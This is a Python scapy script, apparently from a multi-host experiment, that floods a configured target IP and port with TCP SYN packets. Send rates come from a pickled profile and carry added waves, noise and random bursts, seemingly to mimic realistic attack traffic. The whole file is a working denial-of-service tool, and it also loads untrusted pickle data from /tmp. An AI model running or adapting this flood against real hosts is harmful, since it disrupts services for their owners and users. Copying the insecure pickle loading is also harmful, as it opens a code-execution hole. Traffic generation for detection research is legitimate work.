from scapy.all import *
import argparse
import json
import random
import subprocess
import time
import math
import config
import pickle

random.seed(43)

# shouldnt use config file
TARGET_IP = config.TARGET_IP
TARGET_PORT = config.TARGET_PORT
INTERVAL = config.INTERVAL
TOTAL_DURATION = config.TOTAL_DURATION
ATTACK_SCALE = config.ATTACK_SCALE

parser = argparse.ArgumentParser()
parser.add_argument("--source-ip", help="Local IPv4 address to send from")
parser.add_argument("--start-time", type=float, help="Shared experiment start (Unix timestamp)")
args = parser.parse_args()

if args.source_ip:
    interfaces = json.loads(
        subprocess.check_output(["ip", "-j", "-4", "addr", "show"], text=True)
    )
    local_ips = {
        address["local"]
        for interface in interfaces
        for address in interface.get("addr_info", [])
    }
    if args.source_ip not in local_ips:
        parser.error(f"--source-ip {args.source_ip} is not assigned to this machine")

source_ip = args.source_ip or conf.route.route(TARGET_IP)[1]

print(f"Sending from {source_ip} to {TARGET_IP}:{TARGET_PORT}", flush=True)

path = "/tmp/ip_" + str(source_ip) + "_attack_scheduler.pkl"

with open(path, "rb") as file:
    profile = pickle.load(file)["values"]

# profile = [
#     100,
#     300,
#     800,
#     2000,
#     1000,
#     500,
# ]

profile = [x * ATTACK_SCALE for x in profile]

start_time = args.start_time if args.start_time is not None else time.time()
time.sleep(max(0.0, start_time - time.time()))

while time.time() - start_time < TOTAL_DURATION:

    elapsed = time.time() - start_time

    idx = int(elapsed // INTERVAL) % len(profile)
    next_idx = (idx + 1) % len(profile)

    progress = (elapsed % INTERVAL) / INTERVAL

    base_rate = (
        profile[idx] * (1 - progress)
        + profile[next_idx] * progress
    )

    micro_wave = 0.2 * math.sin(2 * math.pi * elapsed / 5)
    noise = random.uniform(-0.15, 0.15)

    rate = base_rate * (1 + micro_wave + noise)

    if random.random() < 0.1:
        rate *= random.uniform(2, 5)

    rate = max(1, int(rate))

    pkt = (
        IP(src = source_ip, dst = TARGET_IP)
        / TCP(
            sport = RandShort(),
            dport = TARGET_PORT,
            flags = "S"
        )
    )

    send(pkt, count = rate, verbose = False)

    # print(
    #     f"{elapsed:6.1f}s | "
    #     f"phase={idx} -> {next_idx} | "
    #     f"pps={rate}"
    # )

    time.sleep(0.01)
